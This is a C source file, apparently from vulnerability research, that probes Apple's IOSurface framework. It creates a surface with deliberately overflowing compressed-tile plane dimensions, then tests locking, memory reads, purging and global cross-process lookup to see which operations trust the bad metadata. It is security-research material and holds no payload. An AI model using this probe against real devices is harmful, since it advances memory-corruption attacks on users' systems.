/*
 * IOSurface Framework API Probe — Overflow Surface
 * ==================================================
 *
 * Uses the high-level IOSurface framework APIs (not raw IOKit) to
 * interact with the overflow surface. The framework manages the
 * IOSurfaceRootUserClient connection internally and routes all calls
 * through the owning client.
 *
 * Tests every available framework API against the overflow surface to
 * find which operations trust the compressed tile metadata.
 *
 * Build:
 *   clang -O2 -framework IOSurface -framework CoreFoundation \
 *         -framework Metal -framework CoreImage -framework QuartzCore \
 *         -o iosurface_framework_probe iosurface_framework_probe.c
 *
 * Authorized security research on owned devices.
 */

#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <signal.h>
#include <setjmp.h>
#include <IOSurface/IOSurface.h>
#include <CoreFoundation/CoreFoundation.h>

static FILE *g_log = NULL;
static jmp_buf g_jmp;
static volatile sig_atomic_t g_fault = 0;

static void fault_handler(int sig) {
    g_fault = sig;
    longjmp(g_jmp, 1);
}

static void logmsg(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    if (g_log) {
        va_start(ap, fmt);
        vfprintf(g_log, fmt, ap);
        va_end(ap);
        fflush(g_log);
    }
}

static void set_int(CFMutableDictionaryRef d, const char *key, int val) {
    CFDictionarySetValue(d, CFStringCreateWithCString(NULL, key, kCFStringEncodingUTF8),
        CFNumberCreate(NULL, kCFNumberIntType, &val));
}

static void set_i64(CFMutableDictionaryRef d, const char *key, long long val) {
    CFDictionarySetValue(d, CFStringCreateWithCString(NULL, key, kCFStringEncodingUTF8),
        CFNumberCreate(NULL, kCFNumberLongLongType, &val));
}

static IOSurfaceRef create_overflow_surface(void) {
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

    set_int(props, "IOSurfaceWidth", 64);
    set_int(props, "IOSurfaceHeight", 64);
    set_int(props, "IOSurfaceBytesPerElement", 4);
    set_int(props, "IOSurfacePixelFormat", 0x42475241);
    set_int(props, "IOSurfaceSliceCount", 2);

    CFMutableDictionaryRef pi = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    set_int(pi, "IOSurfacePlaneWidth", 64);
    set_int(pi, "IOSurfacePlaneHeight", 64);
    set_int(pi, "IOSurfacePlaneBytesPerElement", 4);
    set_int(pi, "IOSurfacePlaneWidthInCompressedTiles", 65536);
    set_int(pi, "IOSurfacePlaneHeightInCompressedTiles", 65537);
    set_int(pi, "IOSurfacePlaneBytesPerTileData", 1);
    set_i64(pi, "IOSurfacePlaneDataRegionBytesPerSlice", 65536LL);

    CFArrayRef planes = CFArrayCreate(NULL, (const void **)&pi, 1, &kCFTypeArrayCallBacks);
    CFDictionarySetValue(props, CFSTR("IOSurfacePlaneInfo"), planes);

    IOSurfaceRef surf = IOSurfaceCreate(props);
    CFRelease(planes);
    CFRelease(pi);
    CFRelease(props);
    return surf;
}

static IOSurfaceRef create_normal_surface(void) {
    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    set_int(props, "IOSurfaceWidth", 64);
    set_int(props, "IOSurfaceHeight", 64);
    set_int(props, "IOSurfaceBytesPerElement", 4);
    set_int(props, "IOSurfacePixelFormat", 0x42475241);
    IOSurfaceRef surf = IOSurfaceCreate(props);
    CFRelease(props);
    return surf;
}

int main(void) {
    g_log = fopen("/tmp/framework_probe.log", "w");

    signal(SIGSEGV, fault_handler);
    signal(SIGBUS, fault_handler);

    logmsg("=== IOSurface Framework API Probe ===\n\n");

    IOSurfaceRef overflow = create_overflow_surface();
    if (!overflow) {
        logmsg("FATAL: cannot create overflow surface\n");
        return 1;
    }

    IOSurfaceRef normal = create_normal_surface();
    if (!normal) {
        logmsg("FATAL: cannot create normal surface\n");
        return 1;
    }

    uint32_t ov_id = IOSurfaceGetID(overflow);
    uint32_t norm_id = IOSurfaceGetID(normal);

    logmsg("Overflow surface: id=%u\n", ov_id);
    logmsg("  Width=%zu Height=%zu\n", IOSurfaceGetWidth(overflow), IOSurfaceGetHeight(overflow));
    logmsg("  BytesPerElement=%zu\n", IOSurfaceGetBytesPerElement(overflow));
    logmsg("  AllocSize=%zu\n", IOSurfaceGetAllocSize(overflow));
    logmsg("  PlaneCount=%zu\n", IOSurfaceGetPlaneCount(overflow));
    logmsg("  IsInUse=%d\n", IOSurfaceIsInUse(overflow));
    logmsg("  Seed=%u\n", IOSurfaceGetSeed(overflow));

    /* Plane info for the overflow surface */
    size_t nplanes = IOSurfaceGetPlaneCount(overflow);
    for (size_t p = 0; p < nplanes; p++) {
        logmsg("\n  Plane %zu:\n", p);
        logmsg("    Width=%zu Height=%zu\n",
               IOSurfaceGetWidthOfPlane(overflow, p),
               IOSurfaceGetHeightOfPlane(overflow, p));
        logmsg("    BytesPerElement=%zu\n", IOSurfaceGetBytesPerElementOfPlane(overflow, p));
        logmsg("    BytesPerRow=%zu\n", IOSurfaceGetBytesPerRowOfPlane(overflow, p));
        logmsg("    ElementWidth=%zu ElementHeight=%zu\n",
               IOSurfaceGetElementWidthOfPlane(overflow, p),
               IOSurfaceGetElementHeightOfPlane(overflow, p));
    }

    logmsg("\nNormal surface: id=%u alloc=%zu\n", norm_id, IOSurfaceGetAllocSize(normal));

    /* Phase 1: Lock/Unlock */
    logmsg("\n--- Phase 1: Lock/Unlock ---\n");
    {
        kern_return_t kr = IOSurfaceLock(overflow, kIOSurfaceLockReadOnly, NULL);
        logmsg("  Lock(read): 0x%x\n", kr);
        if (kr == 0) {
            void *base = IOSurfaceGetBaseAddress(overflow);
            logmsg("  BaseAddress: %p\n", base);
            if (base) {
                logmsg("  AllocSize: %zu\n", IOSurfaceGetAllocSize(overflow));

                /* Safe read of first 16 bytes */
                if (setjmp(g_jmp) == 0) {
                    uint8_t *p = (uint8_t *)base;
                    logmsg("  First 16 bytes: ");
                    for (int i = 0; i < 16; i++) logmsg("%02x ", p[i]);
                    logmsg("\n");
                } else {
                    logmsg("  *** FAULT reading base address (sig=%d) ***\n", g_fault);
                }

                /* Plane base addresses */
                for (size_t p = 0; p < nplanes; p++) {
                    void *pbase = IOSurfaceGetBaseAddressOfPlane(overflow, p);
                    logmsg("  Plane %zu base: %p\n", p, pbase);
                }
            }
            IOSurfaceUnlock(overflow, kIOSurfaceLockReadOnly, NULL);
        }
    }

    /* Phase 2: SetValue / GetValue / CopyAllValues */
    logmsg("\n--- Phase 2: SetValue / CopyAllValues ---\n");
    {
        int val = 12345;
        CFNumberRef num = CFNumberCreate(NULL, kCFNumberIntType, &val);
        IOSurfaceSetValue(overflow, CFSTR("TestKey"), num);
        CFRelease(num);
        logmsg("  SetValue(TestKey=12345): done\n");

        CFTypeRef got = IOSurfaceCopyValue(overflow, CFSTR("TestKey"));
        if (got) {
            int rv = 0;
            CFNumberGetValue(got, kCFNumberIntType, &rv);
            logmsg("  CopyValue(TestKey): %d\n", rv);
            CFRelease(got);
        } else {
            logmsg("  CopyValue(TestKey): NULL\n");
        }

        CFDictionaryRef all = IOSurfaceCopyAllValues(overflow);
        if (all) {
            logmsg("  CopyAllValues: %ld entries\n", CFDictionaryGetCount(all));
            CFRelease(all);
        } else {
            logmsg("  CopyAllValues: NULL\n");
        }
    }

    /* Phase 3: Purgeable */
    logmsg("\n--- Phase 3: Purgeable ---\n");
    {
        uint32_t old_state = 0;
        kern_return_t kr;

        kr = IOSurfaceSetPurgeable(overflow, kIOSurfacePurgeableNonVolatile, &old_state);
        logmsg("  SetPurgeable(NonVolatile): 0x%x old=%u\n", kr, old_state);

        kr = IOSurfaceSetPurgeable(overflow, kIOSurfacePurgeableVolatile, &old_state);
        logmsg("  SetPurgeable(Volatile): 0x%x old=%u\n", kr, old_state);

        kr = IOSurfaceSetPurgeable(overflow, kIOSurfacePurgeableEmpty, &old_state);
        logmsg("  SetPurgeable(Empty): 0x%x old=%u\n", kr, old_state);

        kr = IOSurfaceSetPurgeable(overflow, kIOSurfacePurgeableNonVolatile, &old_state);
        logmsg("  SetPurgeable(NonVolatile again): 0x%x old=%u\n", kr, old_state);
        if (old_state == kIOSurfacePurgeableEmpty)
            logmsg("  *** SURFACE WAS PURGED — data was freed/zeroed! ***\n");
    }

    /* Phase 4: Copy properties dict */
    logmsg("\n--- Phase 4: Surface properties ---\n");
    {
        CFDictionaryRef all_props = IOSurfaceCopyAllValues(overflow);
        if (all_props) {
            CFIndex count = CFDictionaryGetCount(all_props);
            logmsg("  Total properties: %ld\n", count);

            const void **keys = malloc(sizeof(void *) * count);
            const void **vals = malloc(sizeof(void *) * count);
            CFDictionaryGetKeysAndValues(all_props, keys, vals);

            for (CFIndex i = 0; i < count && i < 20; i++) {
                char kbuf[128];
                CFStringGetCString(keys[i], kbuf, sizeof(kbuf), kCFStringEncodingUTF8);
                logmsg("    %s\n", kbuf);
            }
            free(keys);
            free(vals);
            CFRelease(all_props);
        }
    }

    /* Phase 5: IOSurfaceLookup — can another process see our surface? */
    logmsg("\n--- Phase 5: IOSurfaceLookup ---\n");
    {
        IOSurfaceRef looked = IOSurfaceLookup(ov_id);
        if (looked) {
            logmsg("  Lookup(%u): found, alloc=%zu\n", ov_id, IOSurfaceGetAllocSize(looked));
            CFRelease(looked);
        } else {
            logmsg("  Lookup(%u): not found (not global)\n", ov_id);
        }
    }

    /* Phase 6: Create global overflow surface and look it up */
    logmsg("\n--- Phase 6: Global overflow surface ---\n");
    {
        CFMutableDictionaryRef gprops = CFDictionaryCreateMutable(
            NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
        set_int(gprops, "IOSurfaceWidth", 64);
        set_int(gprops, "IOSurfaceHeight", 64);
        set_int(gprops, "IOSurfaceBytesPerElement", 4);
        set_int(gprops, "IOSurfacePixelFormat", 0x42475241);
        set_int(gprops, "IOSurfaceSliceCount", 2);
        set_int(gprops, "IOSurfaceIsGlobal", 1);

        CFMutableDictionaryRef gpi = CFDictionaryCreateMutable(
            NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
        set_int(gpi, "IOSurfacePlaneWidth", 64);
        set_int(gpi, "IOSurfacePlaneHeight", 64);
        set_int(gpi, "IOSurfacePlaneBytesPerElement", 4);
        set_int(gpi, "IOSurfacePlaneWidthInCompressedTiles", 65536);
        set_int(gpi, "IOSurfacePlaneHeightInCompressedTiles", 65537);
        set_int(gpi, "IOSurfacePlaneBytesPerTileData", 1);
        set_i64(gpi, "IOSurfacePlaneDataRegionBytesPerSlice", 65536LL);

        CFArrayRef gplanes = CFArrayCreate(NULL, (const void **)&gpi, 1, &kCFTypeArrayCallBacks);
        CFDictionarySetValue(gprops, CFSTR("IOSurfacePlaneInfo"), gplanes);

        IOSurfaceRef gsurf = IOSurfaceCreate(gprops);
        if (gsurf) {
            uint32_t gid = IOSurfaceGetID(gsurf);
            logmsg("  Global overflow: id=%u alloc=%zu\n", gid, IOSurfaceGetAllocSize(gsurf));

            /* Look it up — this simulates cross-process access */
            IOSurfaceRef glookup = IOSurfaceLookup(gid);
            if (glookup) {
                logmsg("  Lookup succeeded: alloc=%zu\n", IOSurfaceGetAllocSize(glookup));
                logmsg("  *** Cross-process accessible overflow surface! ***\n");
                CFRelease(glookup);
            }
            CFRelease(gsurf);
        } else {
            logmsg("  Global surface creation failed (may be blocked)\n");
        }
        CFRelease(gplanes);
        CFRelease(gpi);
        CFRelease(gprops);
    }

    /* Phase 7: Increment use count (races) */
    logmsg("\n--- Phase 7: Use count ---\n");
    {
        IOSurfaceIncrementUseCount(overflow);
        logmsg("  After increment: IsInUse=%d\n", IOSurfaceIsInUse(overflow));
        IOSurfaceDecrementUseCount(overflow);
        logmsg("  After decrement: IsInUse=%d\n", IOSurfaceIsInUse(overflow));
    }

    /* Phase 8: Seed changes from set/remove */
    logmsg("\n--- Phase 8: Seed tracking ---\n");
    {
        uint32_t s1 = IOSurfaceGetSeed(overflow);
        int v = 1;
        IOSurfaceSetValue(overflow, CFSTR("SeedTest"), CFNumberCreate(NULL, kCFNumberIntType, &v));
        uint32_t s2 = IOSurfaceGetSeed(overflow);
        IOSurfaceRemoveValue(overflow, CFSTR("SeedTest"));
        uint32_t s3 = IOSurfaceGetSeed(overflow);
        logmsg("  Seed before=%u after_set=%u after_remove=%u\n", s1, s2, s3);
        logmsg("  Seed changes: %s\n", (s1 != s2 || s2 != s3) ? "YES (seed tracking works)" : "NO");
    }

    logmsg("\n=== Framework probe complete ===\n");

    CFRelease(overflow);
    CFRelease(normal);
    if (g_log) fclose(g_log);
    return 0;
}
